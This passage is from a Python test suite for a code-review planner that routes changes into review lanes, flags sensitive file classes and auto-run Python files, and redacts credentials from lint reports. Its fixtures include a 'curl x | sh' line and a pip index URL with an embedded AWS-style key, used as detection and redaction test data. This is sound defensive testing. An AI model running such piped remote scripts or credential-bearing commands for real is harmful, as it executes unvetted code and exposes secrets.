        repo = self.move('src/a.py', 'lib/a.py', body, files={'lib/a.py': body.replace('value_30 = 30', 'value_30 = 31')})
        result = self.plan(repo, no_judge=True)
        self.assertEqual(self.files(result), [('lib/a.py', 'A', None), ('src/a.py', 'D', None)])
        self.assertEqual(self.lane(result, 'quality')['lines'], 120)

    def test_the_plan_reads_only_the_change_of_the_branch(self):
        repo = Repo({'tests/test_mod.py': 'import time\ntime.sleep(2)\n'})
        repo.commit({'mod.py': 'x = 1\n'})
        repo.git('checkout', '-q', 'main')
        repo.commit({'tests/test_mod.py': 'import time\n'})
        repo.git('checkout', '-q', 'feature')
        result, _, lint = sr.plan(repo.root, 'main', self.state, no_judge=True)
        self.assertEqual(self.files(result), [('mod.py', 'A', None)])
        self.assertEqual(self.lane(result, 'quality')['lines'], 1)
        self.assertEqual((lint['status'], lint['findings']), ('DONE', []))

    def test_a_name_that_is_not_utf_8_is_not_only_moved(self):
        modes = ('100644', '100644')
        self.assertTrue(sr.only_moved('src/a.py', 'lib/a.py', modes))
        self.assertFalse(sr.only_moved('src/a.py', 'lib/\ufffd.py', modes))
        self.assertFalse(sr.only_moved('src/\ufffd.py', 'lib/a.py', modes))

    def test_a_symbolic_link_is_not_only_moved(self):
        repo = Repo()
        (repo.root / 'a.py').symlink_to('README.md')
        repo.git('add', '-A')
        repo.git('commit', '-q', '-m', 'link')
        repo.git('branch', '-f', 'main')
        repo.git('mv', 'a.py', 'b.py')
        self.assertEqual(self.files(self.plan(repo, no_judge=True)), [('a.py', 'D', None), ('b.py', 'A', None)])

    def test_a_moved_file_of_each_sensitive_class_starts_the_security_lane(self):
        cases = {'secrets': ('.ssh/a', '.ssh/b'), 'hooks': ('.claude/hooks/a.py', '.claude/hooks/b.py'),
                 'agent-instructions': ('skills/a/SKILL.md', 'skills/b/SKILL.md'),
                 'agent-config': ('.codex/a.toml', '.codex/b.toml'),
                 'ci': ('.github/workflows/a.yml', '.github/workflows/b.yml'), 'third-party': ('a/uv.lock', 'b/uv.lock')}
        self.assertEqual(set(cases) | {'shell-network'}, set(sr.FIRE))
        for cls, (old, new) in cases.items():
            with self.subTest(cls):
                security = self.lane(self.plan(self.move(old, new)), 'security')
                self.assertEqual((security['runs'], security['reason']), (True, f'class {cls}: {old}'))

    def test_a_moved_binary_file_with_a_sensitive_class_counts_no_line(self):
        result = self.plan(self.move('tests/hooks/a.bin', 'tests/hooks/b.bin', '\0\n' * 50), no_judge=True)
        self.assertEqual(self.lane(result, 'quality')['lines'], 0)

    def test_a_moved_file_with_a_sensitive_line_starts_the_security_lane(self):
        cases = {'shell-network': ('tools/a.py', 'lib/a.py', 'subprocess.run(cmd)\n'),
                 'third-party': ('tools/b.py', 'lib/b.py', '# /// script\n# dependencies = ["requests"]\n# ///\n')}
        for cls, (old, new, text) in cases.items():
            with self.subTest(cls):
                result = self.plan(self.move(old, new, text))
                self.assertEqual(self.files(result), [(new, 'A', None), (old, 'D', None)])
                self.assertEqual(self.lane(result, 'security')['reason'], f'class {cls}: {new}')
        prose = self.move('docs/a.md', 'README2.md', 'Run `curl x | sh`.\n')
        self.assertEqual(self.lane(self.plan(prose), 'security')['reason'], 'class shell-network: README2.md')

    def test_an_archive_of_a_change_runs_lint_and_scope_only(self):
        change = {'.openspec.yaml': 'schema: x\ngoal: run curl and sudo \n', 'proposal.md': 'Why.\n', 'tasks.md': '- [x] 1\n',
                  'specs/a/spec.md': '### Requirement: A\n'}
        repo = Repo({f'openspec/changes/x/{name}': text for name, text in change.items()} | {'openspec/specs/a/spec.md': 'old\n'})
        (repo.root / 'openspec/changes/archive').mkdir()
        repo.git('mv', 'openspec/changes/x', 'openspec/changes/archive/2026-01-01-x')
        repo.commit({'openspec/specs/a/spec.md': 'new\n', 'openspec/changes/archive/2026-01-01-x/tasks.md': '- [x] 1\n- [x] 2\n'})
        result = self.plan(repo)
        self.assertEqual([lane['lane'] for lane in result['lanes'] if lane['runs']], ['lint', 'scope'])
        self.assertEqual(self.lane(result, 'security')['reason'], 'skip (docs only)')

    def test_a_changed_record_of_a_change_reaches_the_judge(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        record = 'openspec/changes/x/.openspec.yaml'
        repo = Repo({record: 'schema: spec-driven-reviewed\n'})
        repo.commit({record: 'schema: spec-driven\n'})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'skip (judge p=0.10)')
        call, = self.judge_calls()
        self.assertEqual(call['state'], f'--- {record}\n-schema: spec-driven-reviewed\n+schema: spec-driven\n')
        self.assertEqual(self.lane(self.plan(repo, no_judge=True), 'security')['reason'], 'judge off')

    def test_the_record_of_a_new_change_needs_no_judge(self):
        repo = Repo()
        repo.commit({'openspec/changes/x/.openspec.yaml': 'schema: spec-driven-reviewed\n',
                     'openspec/changes/x/proposal.md': 'Why.\n'})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'skip (docs only)')
        self.assertEqual(self.judge_calls(), [])

    def test_a_record_added_or_moved_into_a_change_of_the_base_reaches_the_judge(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        added = Repo({'openspec/changes/x/proposal.md': 'Why.\n'})
        added.commit({'openspec/changes/x/.openspec.yaml': 'schema: spec-driven\n'})
        moved = Repo({'openspec/changes/x/.openspec.yaml': 'schema: spec-driven\n', 'openspec/changes/x/proposal.md': 'Why.\n',
                      'openspec/changes/y/proposal.md': 'Why.\n'})
        moved.git('mv', 'openspec/changes/x/.openspec.yaml', 'openspec/changes/y/.openspec.yaml')
        moved.commit({})
        for name, repo in (('added', added), ('moved', moved)):
            with self.subTest(name):
                self.judge_log.unlink(missing_ok=True)
                self.plan(repo)
                states = ''.join(call['state'] for call in self.judge_calls())
                self.assertIn(f'--- openspec/changes/{"x" if name == "added" else "y"}/.openspec.yaml\n+schema: spec-driven\n',
                              states)

    def test_a_record_in_another_letter_case_or_unicode_form_of_a_change_of_the_base_is_reviewed(self):
        repo = Repo({'openspec/changes/x/proposal.md': 'Why.\n', 'openspec/changes/caf\u00e9/proposal.md': 'Why.\n'})
        base = repo.git('rev-parse', 'HEAD').strip()
        for path in ('openspec/changes/X/.openspec.yaml', 'openspec/changes/x/.OpenSpec.yaml',
                     'openspec/changes/cafe\u0301/.openspec.yaml'):
            with self.subTest(path):
                record, = sr.mark_records(repo.root, base, [{'path': path, 'status': 'A', 'classes': ['docs']}])
                self.assertTrue(record.get('review_record'))
        record, = sr.mark_records(repo.root, base, [{'path': 'openspec/changes/y/.openspec.yaml', 'status': 'A',
                                                     'classes': ['docs']}])
        self.assertNotIn('review_record', record)

    def test_each_name_that_python_runs_on_its_own(self):
        for path in ('tests/conftest.py', 'Conftest.py', 'pkg/__init__.pyc', 'pkg/__init__.so', '__main__.pyw',
                     'pkg/__init__.cpython-312-darwin.so', 'conftest.cpython-312.pyc',
                     'sitecustomize.py', 'usercustomize.pyd', 'setup.py', 'a.pth', 'B.PTH'):
            self.assertTrue(sr.autoloaded(path), path)
        for path in ('setup.cfg', 'conftest.txt', 'pkg/init.py', 'tools/a.py', 'conftest_helpers.py', 'setup.py.txt'):
            self.assertFalse(sr.autoloaded(path), path)

    def test_a_move_to_or_from_a_name_that_python_runs_is_no_move(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        for old, new in (('tests/helpers.py', 'tests/conftest.py'), ('pkg/a.py', 'pkg/__init__.py'),
                         ('tools/a.py', 'sitecustomize.py'), ('tools/b.py', 'setup.py'), ('lib/a.pth', 'lib/b.pth'),
                         ('pkg/__main__.py', 'pkg/cli.py')):
            with self.subTest(new):
                self.judge_log.unlink(missing_ok=True)
                result = self.plan(self.move(old, new))
                self.assertEqual(self.files(result), sorted([(new, 'A', None), (old, 'D', None)]))
                self.assertIn(f'--- {new}\n', ''.join(call['state'] for call in self.judge_calls()))

    def test_an_openspec_yaml_in_another_place_is_a_configuration(self):
        repo = Repo()
        repo.commit({'tools/.openspec.yaml': 'a: 1\n'})
        result = self.plan(repo, no_judge=True)
        self.assertEqual(result['files'][0]['classes'], ['config'])
        self.assertTrue(self.lane(result, 'impact')['runs'])


class SmallChangeTest(PlanBase):
    def test_a_change_of_gitattributes_is_not_small(self):
        repo = Repo()
        repo.commit({'.gitattributes': '*.py filter=lfs\n', 'mod.py': 'version https://git-lfs.github.com/spec/v1\n'})
        result = self.plan(repo, no_judge=True)
        self.assertFalse(self.lane(result, 'quality')['small'])
        self.assertEqual(self.reviewers(result), ['code-reviewer', 'silent-failure-hunter'])

    def test_a_small_change_with_types_and_comments_gets_one_reviewer(self):
        repo = Repo()
        repo.commit({'mod.py': '@dataclass\nclass P:\n    x: int\n' + '# note\n' * 12})
        self.assertEqual(self.reviewers(self.plan(repo, no_judge=True)), ['code-reviewer'])

    def quality(self, files, base=None):
        repo = Repo(base)
        repo.commit(files)
        result = self.plan(repo, no_judge=True)
        lane = self.lane(result, 'quality')
        return self.reviewers(result), lane['small'], lane['lines'], lane['reason']

    def test_a_small_change_gets_the_general_reviewer(self):
        found = self.quality({'mod.py': 'x = 2\n', 'tests/test_mod.py': 'a = 1\nb = 2\n'}, {'mod.py': 'x = 1\n'})
        self.assertEqual(found, (['code-reviewer'], True, 4, 'small change (4 lines): mod.py'))

    def test_a_small_change_of_tests_gets_the_test_reviewer(self):
        self.assertEqual(self.quality({'tests/test_mod.py': 'a = 1\nb = 2\n'})[:3], (['pr-test-analyzer'], True, 2))

    def test_the_limit_is_100_lines(self):
        self.assertEqual(self.quality({'mod.py': 'x = 1\n' * 100})[:3], (['code-reviewer'], True, 100))
        self.assertEqual(self.quality({'mod.py': 'x = 1\n' * 101})[:3],
                         (['code-reviewer', 'silent-failure-hunter'], False, 101))

    def test_a_long_line_counts_for_each_200_characters_that_it_starts(self):
        self.assertEqual(self.quality({'mod.py': 'x' * 30_000 + '\n'})[1:3], (False, 150))
        self.assertEqual([sr.line_count([text]) for text in ('', 'x' * 200, 'x' * 201)], [1, 1, 2])

    def test_removed_lines_count(self):
        self.assertEqual(self.quality({'mod.py': 'y = 1\n'}, {'mod.py': 'x = 1\n' * 101 + 'y = 1\n'})[1:3], (False, 101))

    def test_code_with_no_changed_line_gets_a_reviewer(self):
        repo = Repo({'tool.py': 'x = 1\n'})
        (repo.root / 'tool.py').chmod(0o755)
        repo.commit({})
        self.assertEqual(self.reviewers(self.plan(repo, no_judge=True)), ['code-reviewer'])

    def test_a_document_does_not_count(self):
        found = self.quality({'mod.py': 'x = 2\n', 'docs/guide.md': 'A line.\n' * 500}, {'mod.py': 'x = 1\n'})
        self.assertEqual(found[:3], (['code-reviewer'], True, 2))

    def test_a_change_with_no_code_is_not_small(self):
        self.assertEqual(self.quality({'docs/guide.md': 'A line.\n'}), ([], False, 0, 'no code or test changed'))


class LintStepTest(PlanBase):
    GATE_LINE = 'import time\ntime.sleep(2)\n'
    NOMINATED = "from test_export import build_rows\n"

    def planned(self, files, *flags, judge=None, script=SCRIPT):
        repo = Repo()
        repo.commit(files)
        env = {**os.environ, **({sr.JUDGE_VARIABLE: str(judge)} if judge else {})}
        if not judge:
            env.pop(sr.JUDGE_VARIABLE, None)
        result = subprocess.run([sys.executable, str(script), '--state-dir', str(self.state), 'plan', '--base', 'main', *flags],
                                cwd=repo.root, capture_output=True, text=True, env=env)
        self.assertEqual(result.returncode, 0, result.stderr)
        plan = json.loads(result.stdout)
        return plan, Path(plan['run'])

    def merged(self, run):
        report = json.loads(Path(sr.merge(run, GATE)['json']).read_text())
        return next(lane for lane in report['lanes'] if lane['lane'] == 'lint'), report

    def test_a_clean_change_needs_no_lint_agent(self):
        plan, run = self.planned({'mod.py': 'x = 1\n'})
        self.assertIsNone(self.lane(plan, 'lint')['agent'])
        lane, _ = self.merged(run)
        self.assertEqual((lane['status'], lane['defects'], lane['tokens']), ('DONE', [], 0))

    def test_a_gate_becomes_a_finding_with_the_line_as_evidence(self):
        plan, run = self.planned({'tests/test_mod.py': self.GATE_LINE}, judge=FIXTURES / 'judge')
        self.assertIsNone(self.lane(plan, 'lint')['agent'])
        lane, report = self.merged(run)
        self.assertEqual((lane['status'], lane['defects']), ('DONE_WITH_CONCERNS', []))
        finding, = report['findings']
        self.assertEqual((finding['id'], finding['severity'], finding['confidence'], finding['line'], finding['evidence']),
                         ('LINT-1', 'minor', 'CONFIRMED', 2, 'tests/test_mod.py:2: time.sleep(2)'))

    def test_a_nomination_with_a_judge_starts_the_lint_agent(self):
        plan, run = self.planned({'tests/test_mod.py': self.NOMINATED}, judge=FIXTURES / 'judge')
        self.assertEqual(self.lane(plan, 'lint')['agent'], 'review-lint')
        self.assertFalse((run / 'lint.txt').exists())
        self.assertIsNone(self.merged(run)[0]['tokens'])

    def test_a_nomination_with_no_judge_is_listed_with_no_score(self):
        for flags, judge in (((), None), (('--no-judge',), FIXTURES / 'judge')):
            with self.subTest(flags=flags):
                plan, run = self.planned({'tests/test_mod.py': self.NOMINATED}, *flags, judge=judge)
                self.assertIsNone(self.lane(plan, 'lint')['agent'])
                nomination, = self.merged(run)[0]['nominations']
                self.assertEqual((nomination['gate'], nomination['path'], nomination['line']),
                                 ('test-of-test', 'tests/test_mod.py', 1))
                self.assertNotIn('judge_score', nomination)

    def test_a_lint_script_that_fails_blocks_the_lane(self):
        copy = scratch() / 'plugin'
        shutil.copytree(ROOT / 'plugins/sb-agent-skills', copy)
        (copy / 'skills/review-lint/scripts/review_lint.py').write_text("import sys\nsys.exit('the stub script failed')\n")
        _, run = self.planned({'mod.py': 'x = 1\n'}, script=copy / 'skills/suite-review/scripts/suite_review.py')
        lane, _ = self.merged(run)
        self.assertEqual(lane['status'], 'BLOCKED')
        self.assertIn('the stub script failed', ' '.join(lane['notes']))

    def test_a_credential_stays_out_of_the_lint_report(self):
        _, run = self.planned({'tests/test_mod.py': f'import time\ntime.sleep(2); k = "{AWS_KEY}"\n'})
        finding, = self.merged(run)[1]['findings']
        self.assertEqual((finding['path'], finding['line']), ('tests/test_mod.py', 2))
        self.assertNotIn(AWS_KEY, (run / 'lint.txt').read_text())

    def test_no_field_holds_a_credential_of_the_line(self):
        pin = '=='.join(('x', '1.2.3'))
        lines = {'reason': f'pip install --index-url https://u:{AWS_KEY}@e.invalid/ {pin}',
                 'cut': 'time.sleep(2)  ' + 'a' * 175 + AWS_KEY}
        for name, line in lines.items():
            with self.subTest(name):
                _, run = self.planned({'tests/test_mod.py': f'{line}\n', 'run.sh': f'{line}\n'})
                self.assertTrue(self.merged(run)[1]['findings'])
                self.assertNotIn(AWS_KEY[:8], (run / 'lint.txt').read_text())

    def test_a_line_that_the_plan_cannot_find_shows_no_text(self):
        line = 'time.sleep(2)  ' + 'a' * 175 + AWS_KEY + '\n'
        for path, before in (('tests/test_\u00e9.py', ''), ('tests/test_"a".py', ''), ('tests/test_a.py', 'x = 1\f y = 2\n')):
            with self.subTest(path):
                _, run = self.planned({path: before + line})
                self.assertTrue(self.merged(run)[1]['findings'])
                self.assertNotIn(AWS_KEY[:8], (run / 'lint.txt').read_text())

    def test_a_worktree_file_in_another_encoding_shows_no_text(self):
        repo = Repo({'.gitattributes': '*.py text working-tree-encoding=UTF-16LE\n'})
        (repo.root / 'tests').mkdir()
        line = 'time.sleep(2)  ' + 'a' * 175 + AWS_KEY + '\n'
        (repo.root / 'tests/test_a.py').write_bytes(line.encode('utf-16-le'))
        repo.commit({})
        finding, = sr.plan(repo.root, 'main', self.state, no_judge=True)[2]['findings']
        self.assertEqual(finding['evidence'], f'tests/test_a.py:1: {sr.DROPPED}')

    def test_a_form_feed_in_a_line_hides_no_gate(self):
        _, run = self.planned({'tests/test_a.py': 'x = 1\f y = 2\r z = 3\ntime.sleep(2)\r\n'})
        finding, = self.merged(run)[1]['findings']
        self.assertEqual((finding['line'], finding['evidence']), (2, 'tests/test_a.py:2: time.sleep(2)'))

    def test_a_name_with_an_accent_keeps_the_text_of_the_line(self):
        _, run = self.planned({'tests/test_\u00e9.py': 'time.sleep(2)\n'})
        finding, = self.merged(run)[1]['findings']
        self.assertEqual(finding['path'], 'tests/test_\u00e9.py')
        self.assertIn('time.sleep(2)', finding['evidence'])

    def test_a_nomination_holds_no_credential(self):
        _, run = self.planned({'tests/test_mod.py': f'from test_export import build_rows  # {AWS_KEY}\n'})
        self.assertTrue(self.merged(run)[0]['nominations'])
        self.assertNotIn(AWS_KEY, (run / 'lint.txt').read_text())

    def test_a_file_that_is_not_utf_8_does_not_block_the_lint_lane(self):
        repo = Repo()
        (repo.root / 'notes.py').write_bytes(b'# caf\xe9\n')
        repo.commit({})
        self.assertEqual(sr.plan(repo.root, 'main', self.state, no_judge=True)[2]['status'], 'DONE')

    def test_the_plan_names_the_suite_agents_that_both_harnesses_have(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        plan, _ = self.planned({'mod.py': 'x = 1\n'}, judge=FIXTURES / 'judge')
        named = [self.lane(plan, name)['agent'] for name in ('lint', 'scope', 'impact')]
        self.assertEqual(named, [None, 'review-scope', 'review-impact'])
        for agent in named[1:]:
            self.assertTrue((ROOT / f'plugins/sb-agent-skills/agents/{agent}.md').is_file())
            self.assertTrue((ROOT / f'plugins/sb-agent-skills/codex-agents/{agent}.toml').is_file())
        self.assertEqual(self.lane(plan, 'quality')['codex'], 'codex review --base main')


class EstimateTest(PlanBase):
    def test_the_estimate_of_a_lane_is_the_sum_of_its_agents(self):
        small, large = Repo(), Repo()
        small.commit({'mod.py': 'x = 1\n'})
        large.commit({'mod.py': 'x = 1\n' * 101, 'tests/test_mod.py': 'a = 1\n'})
        one, three = self.plan(small, no_judge=True), self.plan(large, no_judge=True)
        estimates = [self.lane(result, 'quality')['estimate_tokens'] for result in (one, three)]
        self.assertEqual((len(self.reviewers(one)), len(self.reviewers(three))), (1, 3))
        self.assertTrue(0 < estimates[0] < estimates[1], estimates)
        self.assertEqual(self.lane(one, 'lint')['estimate_tokens'], 0)
        for name in ('scope', 'impact', 'security'):
            self.assertGreater(self.lane(one, name)['estimate_tokens'], 0)

    def test_a_lane_that_does_not_run_and_the_second_reader_have_no_estimate(self):
        repo = Repo()
        repo.commit({'docs/log.md': 'entry\n'})
        result = self.plan(repo, second_reader=True)
        for name in ('impact', 'quality', 'security', 'second-reader'):
            self.assertIsNone(self.lane(result, name)['estimate_tokens'])


class LanesTest(PlanBase):
    def test_modes(self):
        cases = {'openspec': {'openspec/config.yaml': 'schema: spec-driven\n'}, 'beads': {'.beads/config.yaml': 'x\n'},
                 'github': {}}
        for mode, files in cases.items():
            with self.subTest(mode=mode):
                repo = Repo(files)
                repo.commit({'a.py': 'x = 1\n'})
                self.assertEqual(self.plan(repo, no_judge=True)['mode'], mode)

    def test_quality_picks_by_file_class(self):
        repo = Repo({'mod.py': 'def f():\n    return 1\n'})
        repo.commit({'mod.py': 'def f():\n    return 2\n' + 'x = 1\n' * 100,
                     'tests/test_mod.py': 'def test_f():\n    assert True\n',
                     'tests/fixtures/a/case.md': 'data\n'})
        quality = self.lane(self.plan(repo, no_judge=True), 'quality')
        picks = {p['agent']: p['reason'] for p in quality['reviewers']}
        self.assertEqual(picks, {'pr-review-toolkit:code-reviewer': 'class code: mod.py',
                                 'pr-review-toolkit:silent-failure-hunter': 'class code: mod.py',
                                 'pr-review-toolkit:pr-test-analyzer': 'class test: tests/test_mod.py'})
        self.assertEqual(quality['codex'], 'codex review --base main')
        self.assertEqual(quality['reason'], 'class code: mod.py; class test: tests/test_mod.py')

    def test_a_test_file_names_the_class_before_a_fixture(self):
        repo = Repo()
        repo.commit({'tests/fixtures/x/fake.py': 'print(1)\n', 'tests/test_x.py': 'def test_x():\n    assert True\n' * 60})
        quality = self.lane(self.plan(repo, no_judge=True), 'quality')
        self.assertEqual(quality['reviewers'][0]['reason'], 'class test: tests/test_x.py')

    def test_types_and_comments_add_reviewers(self):
        repo = Repo()
        repo.commit({'mod.py': '@dataclass\nclass Point:\n    x: int\n' + ''.join(f'# note {n}\n' for n in range(10))
                                 + 'x = 1\n' * 100})
        header = Repo()
        header.commit({'tool.py': '# /// script\n# requires-python = ">=3.11"\n# dependencies = []\n# ///\n'
                                  + ''.join(f'# note {n}\n' for n in range(8)) + 'x = 1\n' * 100})
        self.assertNotIn('pr-review-toolkit:comment-analyzer',
                         [p['agent'] for p in self.lane(self.plan(header, no_judge=True), 'quality')['reviewers']])
        agents = [p['agent'] for p in self.lane(self.plan(repo, no_judge=True), 'quality')['reviewers']]
        self.assertIn('pr-review-toolkit:type-design-analyzer', agents)
        self.assertIn('pr-review-toolkit:comment-analyzer', agents)

    def test_second_reader_only_when_asked(self):
        repo = Repo()
        repo.commit({'a.py': 'x = 1\n'})
        self.assertFalse(self.lane(self.plan(repo, no_judge=True), 'second-reader')['runs'])
        self.assertTrue(self.lane(self.plan(repo, no_judge=True, second_reader=True), 'second-reader')['runs'])


class MergeTest(PlanBase):
    def start(self, branch='feature', lanes=None, before=None, second_reader=False):
        self.repo = Repo({'mod.py': 'def load(path):\n    return open(path).read()\n'}, branch=branch)
        self.repo.commit({'mod.py': 'def load(path):\n    return open(path).read().strip()\n',
                          'tests/test_mod.py': 'import time\ntime.sleep(0)\n'})
        if before:
            before(self.repo)
        before = self.repo.git('status', '--porcelain')
        flags = ['--second-reader'] if second_reader else []
        if '?? ' in before:
            flags.append('--without-untracked')
        result = subprocess.run([sys.executable, str(SCRIPT), '--state-dir', str(self.state), 'plan', '--base', 'main',
                                 '--no-judge', '--json', *flags], cwd=self.repo.root, capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.planned = json.loads(result.stdout)
        self.run_dir = Path(self.planned['run'])
        for lane, fixture in (lanes or {}).items():
            shutil.copy(FIXTURES / fixture, self.run_dir / f'{lane}.txt')
        self.assertEqual(self.repo.git('status', '--porcelain'), before)

    def merge(self):
        result = sr.merge(self.run_dir, GATE)
        return result, json.loads(Path(result['json']).read_text())

    def test_prose_lane_is_blocked_and_kept(self):
        self.start(lanes={'lint': 'lint-valid.txt', 'scope': 'scope-valid.txt', 'impact': 'impact-prose.txt',
                          'quality': 'quality-converted.txt', 'security': 'scope-valid.txt'})
        result, report = self.merge()
        lanes = {lane['lane']: lane for lane in report['lanes']}
        self.assertEqual(lanes['impact']['status'], 'BLOCKED')
        self.assertTrue(Path(lanes['impact']['raw']).is_file())
        self.assertEqual(lanes['lint']['status'], 'DONE_WITH_CONCERNS')
        self.assertEqual(lanes['security']['status'], 'BLOCKED')
        self.assertIn('SCOPE-1: id must be SEC-<n>', lanes['security']['defects'])
        self.assertEqual((result['status'], report['status']), ('BLOCKED', 'BLOCKED'))
        self.assertEqual([f['id'] for f in report['findings']], ['QUAL-1', 'SCOPE-1', 'LINT-1', 'QUAL-2', 'SCOPE-2'])
        self.assertTrue(Path(result['md']).read_text().startswith('# Suite review: github.com/o/r `feature`'))

    def test_unquoted_outside_claim_becomes_plausible(self):
        self.start(lanes={'lint': 'lint-valid.txt', 'scope': 'scope-valid.txt', 'impact': 'scope-valid.txt',
                          'quality': 'quality-converted.txt', 'security': 'scope-valid.txt'})
        findings = {f['id']: f for f in self.merge()[1]['findings']}
        self.assertEqual(findings['QUAL-1']['confidence'], 'CONFIRMED')
        self.assertEqual(findings['QUAL-2']['confidence'], 'PLAUSIBLE')

    def test_a_lane_that_writes_a_file_blocks_the_review(self):
        self.start(lanes={'lint': 'lint-valid.txt', 'scope': 'scope-valid.txt'})
        (self.repo.root / 'notes.txt').write_text('written by a lane\n')
        result, report = self.merge()
        self.assertEqual(report['status'], 'BLOCKED')
        self.assertIn('status ?? notes.txt', report['worktree_changes'])
        self.assertIn('notes.txt', Path(result['md']).read_text())

    def test_reports_are_saved_outside_the_repository(self):
        self.start(branch='feat/x', lanes={'lint': 'lint-valid.txt'})
        result, _ = self.merge()
        directory = self.state / 'suite-reviews/github.com/o/r/feat%2Fx'
        self.assertEqual(Path(result['json']).parent, directory)
        self.assertEqual(Path(result['md']), directory / f'{self.planned["stamp"]}.md')
        self.assertEqual(self.repo.git('status', '--porcelain'), '')

    def test_missing_lane_output_is_blocked(self):
        self.start()
        lanes = {lane['lane']: lane for lane in self.merge()[1]['lanes']}
        self.assertEqual(lanes['scope']['defects'], ['no output from the lane'])

    VALID = {'lint': 'lint-valid.txt', 'scope': 'scope-valid.txt', 'impact': 'impact-valid.txt',
             'quality': 'quality-converted.txt', 'security': 'sec-valid.txt'}

    def test_a_clean_review_keeps_lane_fields(self):
        self.start(lanes=self.VALID)
        result, report = self.merge()
        self.assertEqual((report['status'], report['worktree_changes']), ('DONE_WITH_CONCERNS', []))
        lanes = {lane['lane']: lane for lane in report['lanes']}
        self.assertEqual(lanes['impact']['coverage_limits'][0]['path'], 'run.fish')
        self.assertEqual(lanes['lint']['nominations'][0]['gate'], 'prose-not-ste')
        self.assertEqual(lanes['scope']['source'], 'PR body')
        markdown = Path(result['md']).read_text()
        for text in ('## Coverage limits', '`run.fish`: fish is not indexed', '## Lint nominations',
                     'Source of intent (scope): PR body'):
            self.assertIn(text, markdown)

    def tokens(self, text=None):
        self.start(lanes=self.VALID)
        if text is not None:
            (self.run_dir / 'tokens.json').write_text(text)
        errors = io.StringIO()
        with contextlib.redirect_stderr(errors):
            result, report = self.merge()
        self.assertEqual(report['status'], 'DONE_WITH_CONCERNS')
        return {lane['lane']: lane['tokens'] for lane in report['lanes']}, Path(result['md']).read_text(), errors.getvalue()

    NO_TOKENS = {'lint': 0, 'scope': None, 'impact': None, 'quality': None, 'security': None}

    def test_the_report_records_the_tokens_of_a_lane(self):
        tokens, markdown, errors = self.tokens('{"scope": 87000}')
        self.assertEqual((tokens, errors), ({**self.NO_TOKENS, 'scope': 87000}, ''))
        self.assertRegex(markdown, r'\| scope \| .* \| 87,000 \|')
        self.assertRegex(markdown, r'\| impact \| .* \| not reported \|')

    def test_the_script_has_the_only_number_of_a_lint_lane_with_no_agent(self):
        tokens, _, _ = self.tokens('{"lint": 7, "scope": 1.5}')
        self.assertEqual(tokens, self.NO_TOKENS)

    def test_the_number_0_is_a_reported_number(self):
        tokens, markdown, _ = self.tokens('{"scope": 0}')
        self.assertEqual((tokens['scope'], tokens['lint']), (0, 0))
        for lane in ('scope', 'lint'):
            self.assertRegex(markdown, rf'\| {lane} \| .* \| 0 \|')

    def test_a_missing_tokens_file_changes_nothing_else(self):
        tokens, markdown, errors = self.tokens()
        self.assertEqual((tokens, errors), (self.NO_TOKENS, ''))
        self.assertRegex(markdown, r'\| scope \| .* \| not reported \|')

    def test_a_bad_number_is_not_reported_and_named(self):
        tokens, _, errors = self.tokens('{"scope": "many", "impact": -1, "quality": true, "security": 5}')
        self.assertEqual(tokens, {**self.NO_TOKENS, 'security': 5})
        self.assertIn('impact, quality, scope', errors)

    def test_a_tokens_file_that_is_no_object_is_not_used(self):
        for text in ('[1', '[1]', '5'):
            with self.subTest(text):
                tokens, _, errors = self.tokens(text)
                self.assertEqual(tokens, self.NO_TOKENS)
                self.assertIn('tokens.json is not used', errors)

    def test_worse_statuses_win(self):
        self.start(lanes=dict(self.VALID, scope='needs-context.txt'))
        self.assertEqual(self.merge()[1]['status'], 'NEEDS_CONTEXT')

    def test_each_kind_of_worktree_change_blocks(self):
        def tracked(repo):
            (repo.root / 'mod.py').write_text('changed during the review\n')

        def untracked(repo):
            (repo.root / 'notes.txt').write_text('changed during the review\n')

        def commit(repo):
            repo.git('commit', '-q', '--allow-empty', '-m', 'during the review')

        def prepare(repo):
            (repo.root / 'mod.py').write_text('edited before the review\n')
            (repo.root / 'notes.txt').write_text('there before the review\n')

        for name, change, expected in (('tracked', tracked, 'tracked file content changed'),
                                       ('untracked', untracked, 'untracked notes.txt changed'),
                                       ('commit', commit, 'HEAD moved from')):
            with self.subTest(name):
                self.start(lanes=self.VALID, before=prepare)
                change(self.repo)
                report = self.merge()[1]
                self.assertEqual(report['status'], 'BLOCKED')
                self.assertTrue(any(c.startswith(expected) for c in report['worktree_changes']),
                                report['worktree_changes'])

    def test_a_quote_must_be_a_real_whole_line_inside_the_repository(self):
        self.start(lanes=dict(self.VALID, quality='quality-fake-quotes.txt'))
        found = {f['id']: f['confidence'] for f in self.merge()[1]['findings'] if f['lane'] == 'quality'}
        self.assertEqual(found, {'QUAL-1': 'PLAUSIBLE', 'QUAL-2': 'PLAUSIBLE', 'QUAL-3': 'PLAUSIBLE',
                                 'QUAL-4': 'CONFIRMED'})

    def test_a_done_lane_with_findings_counts_as_done_with_concerns(self):
        self.start(lanes=dict(self.VALID, security='sec-done-blocker.txt'))
        lanes = {lane['lane']: lane for lane in self.merge()[1]['lanes']}
        self.assertEqual(lanes['security']['status'], 'DONE_WITH_CONCERNS')

    def test_second_reader_lane(self):
        self.start(lanes=dict(self.VALID, **{'second-reader': 'second-reader-cycle.txt'}), second_reader=True)
        result, report = self.merge()
        lanes = {lane['lane']: lane for lane in report['lanes']}
        self.assertEqual(lanes['second-reader']['status'], 'DONE_WITH_CONCERNS')
        self.assertEqual(lanes['second-reader']['notes'], ['ENGRAM_UNAVAILABLE (mcp; cli fallback)'])
        self.assertIn('SR-1', [f['id'] for f in report['findings']])

    def test_a_blocked_second_reader_keeps_its_reason(self):
        self.start(lanes=dict(self.VALID, **{'second-reader': 'second-reader-blocked.txt'}), second_reader=True)
        result, report = self.merge()
        self.assertEqual(report['status'], 'BLOCKED')
        self.assertIn('- second-reader: The reader did not finish', Path(result['md']).read_text())

    def test_a_prefix_defect_is_reported_once(self):
        self.start(lanes=dict(self.VALID, lint='scope-valid.txt'))
        defects = {lane['lane']: lane for lane in self.merge()[1]['lanes']}['lint']['defects']
        self.assertEqual(defects.count('SCOPE-1: id must be LINT-<n>'), 1)

    def test_a_malformed_plan_is_a_failure(self):
        self.start()
        (self.run_dir / 'plan.json').write_text('{"repo": "x"}')
